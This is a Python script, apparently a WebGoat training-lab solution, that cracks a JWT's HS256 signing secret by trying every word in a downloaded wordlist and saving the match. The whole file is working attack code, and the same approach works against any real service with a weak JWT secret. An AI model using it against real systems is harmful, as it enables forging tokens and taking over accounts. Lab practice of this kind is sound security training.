
#This code pretend to get the admin code
#Decript the JWT token by brute forcing the secret key using a wordlist
import jwt
from jwt import JWT
from jwt.jwk import OctetJWK
from jwt.exceptions import JWTDecodeError
import requests
import logging
import sys

token = "eyJhbGciOiJIUzI1NiJ9.eyJpc3MiOiJXZWJHb2F0IFRva2VuIEJ1aWxkZXIiLCJhdWQiOiJ3ZWJnb2F0Lm9yZyIsImlhdCI6MTc2NDM1OTYzNiwiZXhwIjoxNzY0MzU5Njk2LCJzdWIiOiJ0b21Ad2ViZ29hdC5vcmciLCJ1c2VybmFtZSI6IlRvbSIsIkVtYWlsIjoidG9tQHdlYmdvYXQub3JnIiwiUm9sZSI6WyJNYW5hZ2VyIiwiUHJvamVjdCBBZG1pbmlzdHJhdG9yIl19.pqcAW_s8MsQBEmFUVPHgUyEEUMmqL_foRQqUUlH-ehY"

wordlist_url = "https://raw.githubusercontent.com/first20hours/google-10000-english/master/google-10000-english-no-swears.txt"

response = requests.get(wordlist_url)
wordlist = response.text.splitlines()


# Configure logging: file + console
log_filename = "brute_output.log"
logging.basicConfig(
	level=logging.INFO,
	format="%(asctime)s %(levelname)s: %(message)s",
	handlers=[
		logging.FileHandler(log_filename, encoding="utf-8"),
		logging.StreamHandler(sys.stdout),
	],
)
logger = logging.getLogger("bruteforce_jwt")

# Mover la instancia de JWT fuera del bucle para evitar recrearla cada iteración
jwter = JWT()
progress_interval = 100

logger.info("Starting brute-force search using %d candidate keys", len(wordlist))

for idx, secret in enumerate(wordlist, start=1):
	try:
		key = OctetJWK(secret.encode("utf-8"))
		decoded = jwter.decode(
			token,
			key=key,
			do_verify=True,
			algorithms={"HS256"},
			do_time_check=False,
		)
		logger.info("Found correct secret key: %s (index %d)", secret, idx)
		logger.info("Decoded payload: %s", decoded)
		with open("found_secret.txt", "w", encoding="utf-8") as f:
			f.write(secret)
		break
	except JWTDecodeError:
		if idx % progress_interval == 0:
			logger.info("Tried %d keys so far, still no match...", idx)
	except Exception as e:
		logger.error("Error with key '%s' (index %d): %s", secret, idx, e)
		# continue on unexpected errors